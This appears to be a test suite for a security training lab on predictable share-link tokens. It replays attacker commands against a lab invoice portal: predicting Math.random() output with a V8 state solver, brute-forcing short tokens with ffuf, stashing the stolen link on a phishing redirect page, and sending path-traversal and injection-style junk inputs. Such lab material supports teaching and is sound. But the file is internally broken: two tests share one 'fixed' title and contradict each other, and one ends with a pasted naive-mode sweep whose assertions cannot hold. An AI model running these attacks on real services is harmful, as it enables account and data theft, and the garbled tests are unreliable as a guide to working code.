import { afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { ORIGINS, a02Base, closeTraceCursors, collectorLog, demoFences, getPage, inAttacker, portalBase, portalSignIn, portalSql, postForm, presenterApi, resetA02Portal, traceCursor } from "./helpers.ts";
import type { TraceCursor } from "./helpers.ts";

// random-share-link: "Share with your accountant" makes a public link to one invoice. Vulnerable's token is
// Math.random() (its own V8 context): Anna's five links let v8-random.py print Erik's next one before he shares.
// Naive's is randomBytes(2): nothing to predict, but ffuf tries all 65 536 and finds his. Fixed's is
// randomBytes(16), kept as its SHA-256 for 7 days. Every attack is the lesson's own fences, replayed in the
// attacker's shell; the share bot is the lesson's victim-bot fence; the Victim pane is the collector's page.

const ID = "random-share-link";
const LESSON = "A02/randomness/share-link.md";
type Mode = "vulnerable" | "naive" | "fixed";
const ERIK_SHARED = "Shared invoice NV-2021-0187 · Erik Lund";
const INVALID = /This link is not valid or has expired\./;

const SHARES = (mode: Mode) =>
  `curl -s -o /dev/null -c ~/${mode}.jar -d customer=anna.berg -d secret=midsommar-pole-7 http://10.68.0.12:3000/v/${ID}/${mode}/login && T=$(for i in 1 2 3 4 5; do curl -s -b ~/${mode}.jar -X POST${mode === "fixed" ? " -H 'Origin: http://127.0.0.1:8082'" : ""} http://10.68.0.12:3000/v/${ID}/${mode}/invoices/NV-2021-0192/share | grep -o 'share/[^"<]*' | cut -d/ -f2; done) && echo $T`;
const PREDICT = `P=$(/opt/tools/v8-random.py $T | head -1) && [ -n "$P" ] && echo "Erik's next share link: share/$P"`;
const STASH = `/opt/tools/use-cookie.py ${ID}/vulnerable $P`;
const SWEEP = (mode: Mode) => `ffuf -s -w /opt/wordlists/hex4.txt -u http://10.68.0.12:3000/v/${ID}/${mode}/share/FUZZ -mr 'Erik Lund'`;
const FFUF = (mode: Mode) => `${SWEEP(mode)} | /opt/tools/use-cookie.py ${ID}/${mode}`;

beforeEach(async () => {
  await resetA02Portal();
  await inAttacker(["rm -f ~/vulnerable.jar ~/naive.jar ~/fixed.jar"]);
});
afterEach(() => closeTraceCursors());

const attacker = async (...lines: string[]) => {
  const r = await inAttacker(lines, 180_000);
  return { code: r.code, out: r.stdout.trim(), err: r.stderr.trim() };
};
/** Resets the portal as the presenter's Reset does (Postgres, the mail catcher, the portal): a fresh generator per mode. */
async function resetPortal(): Promise<void> {
  const res = await fetch(`${ORIGINS.presenter}/api/reset`, {
    method: "POST",
    headers: { origin: ORIGINS.presenter, "content-type": "application/json" },
    body: JSON.stringify({ scope: { kind: "service", name: "portal" } }),
    signal: AbortSignal.timeout(180_000),
  });
  assert.equal(res.status, 200, await res.text());
}
/** Has the victim bot run the lesson's n-th victim-bot fence (Erik shares NV-2021-0187), for `mode`. */
async function erikShares(mode: Mode, index: number): Promise<void> {
  const r = await presenterApi("/api/victim/run", { variant: ID, mode, step: 2, index });
  assert.equal(r.status, 200, r.text);
  const run = JSON.parse(r.text) as { ok: boolean; log: string[] };
  assert.equal(run.ok, true, r.text);
}
const isNote = (prefix: string) => (e: Record<string, unknown>) => e["kind"] === "note" && String(e["detail"]).startsWith(prefix);
/**
 * The tokens of the first `n` `share link from <source>:` notes after the cursor, in the order the presenter
 * stored them (the cursor's `next` finds the first match, so each call asks for a note it has not had yet).
 */
async function sharedTokens(trace: TraceCursor, source: string, n: number): Promise<string[]> {
  const prefix = `share link from ${source}: `;
  const seen: unknown[] = [];
  for (let i = 0; i < n; i++) seen.push(await trace.next((e) => isNote(prefix)(e) && !seen.includes(e), 15_000));
  return seen.map((e) => String((e as Record<string, unknown>)["detail"]).slice(prefix.length));
}
/** The Victim pane's side: the attacker's page 303s to the stashed share link, and that page is Erik's shared invoice. */
async function land(mode: Mode, token: string): Promise<string> {
  const page = await fetch(`${ORIGINS.collector}/phish/use-cookie/${mode}`, { redirect: "manual" });
  assert.equal(page.status, 303);
  assert.deepEqual(page.headers.getSetCookie(), []);
  assert.equal(page.headers.get("location"), `${ORIGINS.portal}/v/${ID}/${mode}/share/${token}`);
  const shared = await getPage(page.headers.get("location")!);
  assert.equal(shared.status, 200);
  return shared.text;
}
const tokensOf = (out: string) => out.split("\n")[0]!.split(" ");

test("the lesson's fences are the ones these tests replay", async () => {
  assert.deepEqual(await demoFences(LESSON), [
    SHARES("vulnerable"), PREDICT, STASH,
    `${SHARES("naive")} && /opt/tools/v8-random.py $T`, FFUF("naive"),
    `${SHARES("fixed")} && /opt/tools/v8-random.py $T`, FFUF("fixed"),
  ]);
  assert.deepEqual(await demoFences(LESSON, "victim-bot"), ["erik-shares-invoice", "erik-shares-invoice", "erik-shares-invoice"]);
  assert.deepEqual(await demoFences(LESSON, "attacker-web"), ["phish/use-cookie", "phish/use-cookie"]);
  assert.deepEqual(await demoFences(LESSON, "victim"), []);
  const all = (await Promise.all(["attacker-terminal", "victim-bot", "attacker-web", "victim", "victim-link"].map((w) => demoFences(LESSON, w)))).flat();
  assert.ok(all.length >= 10 && all.length <= 14, `${all.length} Demo fences`);
});

test("vulnerable: after a Reset and five shares, the first prediction is Erik's link, printed before he shares, and it opens his invoice", { timeout: 300_000 }, async () => {
  await resetPortal();
  const trace = await traceCursor(ID, "portal", "vulnerable");
  const run = await attacker(SHARES("vulnerable"), PREDICT);
  assert.equal(run.code, 0, run.err);
  const anna = tokensOf(run.out);
  assert.equal(anna.length, 5, run.out);
  for (const t of anna) assert.match(t, /^[0-9a-f]{1,14}$/);
  const line = run.out.split("\n")[1]!;
  assert.match(line, /^Erik's next share link: share\/[0-9a-f]{1,14}$/);
  const predicted = line.slice("Erik's next share link: share/".length);
  assert.deepEqual(await sharedTokens(trace, "Math.random()", 5), anna, "Anna's five links, in order");
  // Only now does Erik share: the portal's note for his link names the token the terminal already printed.
  await erikShares("vulnerable", 0);
  assert.equal((await sharedTokens(trace, "Math.random()", 6))[5], predicted);
  const stash = await attacker(`P=${predicted}`, STASH);
  assert.equal(stash.code, 0, stash.err);
  assert.match(stash.out, new RegExp(`^Stashed the share link share/${predicted} for ${ID}/vulnerable`));
  const page = await land("vulnerable", predicted);
  assert.ok(page.includes(ERIK_SHARED), "Erik's shared invoice");
  assert.match(page, /Lingonberry jam, 6 jars/);
  await trace.next((e) => e["kind"] === "note" && e["detail"] === `share link opened: ${predicted} → NV-2021-0187`);
  // The same page from the attacker box, with curl.
  const curl = await attacker(`curl -s http://10.68.0.12:3000/v/${ID}/vulnerable/share/${predicted} | grep -o 'Shared invoice NV[^<]*'`);
  assert.equal(curl.out, ERIK_SHARED);
});

test("naive: the predictor finds no state, and the ffuf sweep finds Erik's token, the only match, within 90 s", { timeout: 300_000 }, async () => {
  const trace = await traceCursor(ID, "portal", "naive");
  const run = await attacker(`${SHARES("naive")} && /opt/tools/v8-random.py $T`);
  assert.equal(run.code, 1, "v8-random.py exits 1");
  for (const t of tokensOf(run.out)) assert.match(t, /^[0-9a-f]{4}$/);
  assert.equal(run.out.split("\n").at(-1), "no state found");
  await erikShares("naive", 1);
  const notes = await sharedTokens(trace, "randomBytes(2)", 6);
  assert.deepEqual(notes.slice(0, 5), tokensOf(run.out));
  const erik = notes[5]!;
  assert.match(erik, /^[0-9a-f]{4}$/);
  const started = Date.now();
  const sweep = await attacker(FFUF("naive"));
  const ms = Date.now() - started;
  assert.ok(ms < 90_000, `the sweep took ${ms} ms`);
  assert.equal(sweep.code, 0, sweep.err);
  assert.match(sweep.out, new RegExp(`^Stashed the share link share/${erik} for ${ID}/naive`));
  assert.ok((await land("naive", erik)).includes(ERIK_SHARED));
  await trace.next((e) => e["kind"] === "note" && e["detail"] === `share link opened: ${erik} → NV-2021-0187`, 15_000);
  // ffuf on its own: Erik's is the only page that names him (Anna's five are hers).
  const plain = await attacker(SWEEP("naive"));
  assert.deepEqual(plain.out.split("\n"), [erik]);
});

test("fixed: no state, no match in the sweep, and Erik's real 22-character link opens his invoice; the trace never carries a token and the table holds only its SHA-256", { timeout: 300_000 }, async () => {
  const trace = await traceCursor(ID, "portal", "fixed");
  const run = await attacker(`${SHARES("fixed")} && /opt/tools/v8-random.py $T`);
  assert.equal(run.code, 1);
  const anna = tokensOf(run.out);
  assert.equal(anna.length, 5, run.out);
  for (const t of anna) assert.match(t, /^[A-Za-z0-9_-]{22}$/);
  assert.equal(run.out.split("\n").at(-1), "no state found");
  await erikShares("fixed", 2);
  // Six links were issued (Anna's five, Erik's from the bot): the trace says so, and shows no token.
  const ISSUED = "share link issued (randomBytes(16), token not logged)";
  const seen: unknown[] = [];
  for (let i = 0; i < 6; i++) seen.push(await trace.next((e) => e["kind"] === "note" && e["detail"] === ISSUED && !seen.includes(e), 15_000));
  // The legitimate flow: Erik shares in his own browser session, the page shows his link, and the accountant opens it.
  const base = portalBase(ID, "fixed");
  const session = await portalSignIn(base, "erik.lund", "lingonberry-2021"); // secret-scan:allow
  const shared = await postForm(`${base}/invoices/NV-2021-0187/share`, {}, session, { origin: ORIGINS.portal });
  assert.equal(shared.status, 200);
  const erik = /data-share-link>([A-Za-z0-9_-]{22})</.exec(shared.text)?.[1];
  assert.ok(erik, "Erik's page shows his 22-character link");
  const missing = await postForm(`${base}/invoices/NV-2021-0187/share`, {}, session);
  assert.equal(missing.status, 403, "Fixed refuses a share POST with no Origin");
  const opened = await getPage(`${a02Base(ID, "fixed")}share/${erik}`);
  assert.equal(opened.status, 200);
  assert.ok(opened.text.includes(ERIK_SHARED));
  await trace.next((e) => e["kind"] === "note" && e["detail"] === "share link opened → NV-2021-0187");
  const keys = (await portalSql(`SELECT token_key FROM share_links WHERE scope = '${ID}/fixed' ORDER BY created`)).trim().split("\n").map((k) => k.trim());
  const hash = (t: string) => createHash("sha256").update(t).digest("hex");
  assert.equal(keys.length, 7, "Anna's five, Erik's from the bot and Erik's own");
  for (const t of [...anna, erik]) assert.ok(keys.includes(hash(t)), "the table holds the token's SHA-256");
  assert.ok(!keys.includes(erik) && !anna.some((t) => keys.includes(t)), "only the hashes are kept");
  const started = Date.now();
  const sweep = await attacker(FFUF("naive"));
  const ms = Date.now() - started;
  assert.ok(ms < 90_000, `the sweep took ${ms} ms`);
  assert.equal(sweep.code, 0, sweep.err);
  assert.match(sweep.out, new RegExp(`^Stashed the share link share/${erik} for ${ID}/naive`));
  assert.ok((await land("naive", erik)).includes(ERIK_SHARED));
  await trace.next((e) => e["kind"] === "note" && e["detail"] === `share link opened: ${erik} → NV-2021-0187`, 15_000);
  // ffuf on its own: Erik's is the only page that names him (Anna's five are hers).
  const plain = await attacker(SWEEP("naive"));
  assert.deepEqual(plain.out.split("\n"), [erik]);
});

test("fixed: no state, no match in the sweep, and Erik's real 22-character link opens his invoice; the table holds only its SHA-256", { timeout: 300_000 }, async () => {
  const trace = await traceCursor(ID, "portal", "fixed");
  const run = await attacker(`${SHARES("fixed")} && /opt/tools/v8-random.py $T`);
  assert.equal(run.code, 1);
  const anna = tokensOf(run.out);
  assert.equal(anna.length, 5, run.out);
  for (const t of anna) assert.match(t, /^[A-Za-z0-9_-]{22}$/);
  assert.equal(run.out.split("\n").at(-1), "no state found");
  await erikShares("fixed", 2);
  const notes = await sharedTokens(trace, "randomBytes(16)", 6);
  assert.deepEqual(notes.slice(0, 5), anna);
  const erik = notes[5]!;
  assert.match(erik, /^[A-Za-z0-9_-]{22}$/);
  // The legitimate flow: the accountant opens Erik's link.
  const opened = await getPage(`${a02Base(ID, "fixed")}share/${erik}`);
  assert.equal(opened.status, 200);
  assert.ok(opened.text.includes(ERIK_SHARED));
  await trace.next((e) => e["kind"] === "note" && e["detail"] === `share link opened: ${erik} → NV-2021-0187`);
  const keys = (await portalSql(`SELECT token_key FROM share_links WHERE scope = '${ID}/fixed' ORDER BY created`)).trim().split("\n").map((k) => k.trim());
  assert.deepEqual(keys.sort(), [...anna, erik].map((t) => createHash("sha256").update(t).digest("hex")).sort(), "only the hashes are kept");
  const started = Date.now();
  const sweep = await attacker(FFUF("fixed"));
  assert.ok(Date.now() - started < 90_000);
  assert.equal(sweep.code, 1);
  assert.equal(sweep.err, "Nothing to stash: the value is empty.");
  // Nothing was stashed for this lesson (the stash may still hold another lesson's fixed value: one per mode, 10 minutes).
  const page = await fetch(`${ORIGINS.collector}/phish/use-cookie/fixed`, { redirect: "manual" });
  assert.doesNotMatch(page.headers.get("location") ?? "", new RegExp(`/v/${ID}/`), "nothing stashed for random-share-link");
  assert.doesNotMatch(await collectorLog(), new RegExp(`use-cookie: ${ID}/fixed`));
  // A link older than 7 days is the 404 page.
  await portalSql(`UPDATE share_links SET created = now() - interval '8 days' WHERE scope = '${ID}/fixed'`);
  const old = await getPage(`${a02Base(ID, "fixed")}share/${erik}`);
  assert.equal(old.status, 404);
  assert.match(old.text, INVALID);
});

test("a share link of one mode does not open in another", { timeout: 120_000 }, async () => {
  const tokens: Record<Mode, string> = { vulnerable: "", naive: "", fixed: "" };
  for (const mode of ["vulnerable", "naive", "fixed"] as const) {
    const r = await attacker(SHARES(mode));
    assert.equal(r.code, 0, r.err);
    tokens[mode] = tokensOf(r.out)[0]!;
    assert.match((await getPage(`${a02Base(ID, mode)}share/${tokens[mode]}`)).text, /Shared invoice NV-2021-0192 · Anna Berg/);
  }
  for (const from of ["vulnerable", "naive", "fixed"] as const) {
    for (const to of ["vulnerable", "naive", "fixed"] as const) {
      if (from === to) continue;
      const r = await getPage(`${a02Base(ID, to)}share/${tokens[from]}`);
      assert.equal(r.status, 404, `${from} on ${to}`);
      assert.match(r.text, INVALID);
    }
  }
  // Fixed keeps hashes: its own table value as a token opens nothing.
  const key = (await portalSql(`SELECT token_key FROM share_links WHERE scope = '${ID}/fixed' LIMIT 1`)).trim();
  assert.equal((await getPage(`${a02Base(ID, "fixed")}share/${key}`)).status, 404);
});

test("a 2000-character token and other junk are the 404 page in every mode, never a 500", async () => {
  for (const mode of ["vulnerable", "naive", "fixed"] as const) {
    // %00 straight to the portal (the gateway itself answers a NUL in the path with its own 400).
    const url = `http://10.68.0.12:3000/v/${ID}/${mode}/share/%00`;
    const nul = await attacker(`curl -s -o /dev/null -w '%{http_code}\\n' ${url}`, `curl -s ${url} | grep -o 'This link is not valid or has expired\\.'`);
    assert.deepEqual(nul.out.split("\n"), ["404", "This link is not valid or has expired."], mode);
    for (const bad of ["a".repeat(2000), "..%2f..%2fadmin", "x'y", "%E2%80%AE", "ffff"]) {
      const r = await getPage(`${a02Base(ID, mode)}share/${bad}`);
      assert.equal(r.status, 404, `${mode} ${bad.slice(0, 20)}`);
      assert.match(r.text, INVALID, `${mode} ${bad.slice(0, 20)}`);
      assert.doesNotMatch(r.text, /NV-2021-/);
    }
  }
});
